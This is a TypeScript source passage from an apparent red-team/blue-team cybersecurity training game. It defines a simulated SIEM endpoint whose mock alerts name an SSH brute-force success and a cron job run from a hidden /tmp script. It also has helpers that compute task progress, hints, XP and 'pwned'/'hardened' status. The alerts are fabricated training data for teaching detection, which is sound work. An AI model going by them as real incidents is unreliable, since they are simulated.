    handleWebProbe(method, path): WebProbeResult {
      if (path.startsWith("/siem/alerts")) {
        return {
          status: 200,
          statusText: "OK",
          headers: { "Content-Type": "application/json" },
          body: JSON.stringify(
            {
              node: "nightwatch-01",
              severity: "HIGH",
              alerts: ["SSH Brute Force Success (185.220.101.44)", "Cron execution from /tmp/.kworker.sh"],
            },
            null,
            2
          ),
          socLogLine: `${nowLogTime()} [siem] ${method} /siem/alerts 200`,
        };
      }
      return {
        status: 404,
        statusText: "Not Found",
        headers: { "Content-Type": "application/json" },
        body: JSON.stringify({ error: "Not found" }),
        socLogLine: `${nowLogTime()} [siem] ${method} ${path} 404`,
      };
    },
  },
];

export function getMachineById(id: string): MachineDefinition | undefined {
  return MACHINES.find((m) => m.id === id);
}

export interface ProgressRow {
  machine_id: string;
  step_id: string;
  phase: "red" | "blue";
  xp_earned: number;
  used_hint: number;
}

export function buildMachineSummary(
  machine: MachineDefinition,
  progressRows: ProgressRow[]
): MachineSummary {
  const mRows = progressRows.filter((r) => r.machine_id === machine.id);
  const completedTaskIds = new Set(mRows.filter((r) => r.phase === "red").map((r) => r.step_id));
  const defenseCompleted = mRows.some((r) => r.phase === "blue" && r.step_id === machine.defense.id);
  const tasksCompleted = machine.tasks.filter((t) => completedTaskIds.has(t.id)).length;
  const tasksTotal = machine.tasks.length;

  let status: MachineSummary["status"] = "unsolved";
  if (tasksCompleted === tasksTotal && defenseCompleted) {
    status = "hardened";
  } else if (tasksCompleted === tasksTotal) {
    status = "pwned";
  } else if (tasksCompleted > 0 || defenseCompleted) {
    status = "in_progress";
  }

  return {
    id: machine.id,
    name: machine.name,
    tagline: machine.tagline,
    difficulty: machine.difficulty,
    category: machine.category,
    os: machine.os,
    ip: machine.ip,
    mitreTags: machine.mitreTags,
    redXpTotal: machine.tasks.reduce((sum, task) => sum + task.xp, 0),
    blueXpTotal: machine.defense.xp,
    tasksTotal,
    tasksCompleted,
    defenseCompleted,
    status,
  };
}

export function buildMachineDetail(
  machine: MachineDefinition,
  progressRows: ProgressRow[],
  unlockedHints: Set<string>
): MachineDetail {
  const summary = buildMachineSummary(machine, progressRows);
  const mRows = progressRows.filter((r) => r.machine_id === machine.id);
  const completedMap = new Map(mRows.map((r) => [r.step_id, r]));

  const tasks: AttackTaskPublic[] = machine.tasks.map((task) => {
    const row = completedMap.get(task.id);
    const hintKey = `${machine.id}:${task.id}`;
    const hintUnlocked = unlockedHints.has(hintKey) || Boolean(row?.used_hint);
    return {
      id: task.id,
      order: task.order,
      phase: "red",
      stage: task.stage,
      title: task.title,
      prompt: task.prompt,
      xp: task.xp,
      hintCost: task.hintCost,
      mitreId: task.mitreId,
      completed: Boolean(row),
      hintUnlocked,
      hintText: hintUnlocked ? task.hintText : undefined,
      usedHint: Boolean(row?.used_hint),
    };
  });

  const defense: DefenseChallengePublic = {
    id: machine.defense.id,
    title: machine.defense.title,
    description: machine.defense.description,
    xp: machine.defense.xp,
    mitreMitigation: machine.defense.mitreMitigation,
    vulnerableFile: machine.defense.vulnerableFile,
    vulnerableCode: machine.defense.vulnerableCode,
    socLogs: machine.defense.socLogs,
    hackerVsSoc: machine.defense.hackerVsSoc,
    options: machine.defense.options.map((opt) => ({
      id: opt.id,
      label: opt.label,
      codePreview: opt.codePreview,
    })),
    completed: summary.defenseCompleted,
  };

  return {
    ...summary,
    briefing: machine.briefing,
    objectives: machine.objectives,
    quickCommands: machine.quickCommands,
    webEndpoints: machine.webEndpoints,
    tasks,
    defense,
  };
}
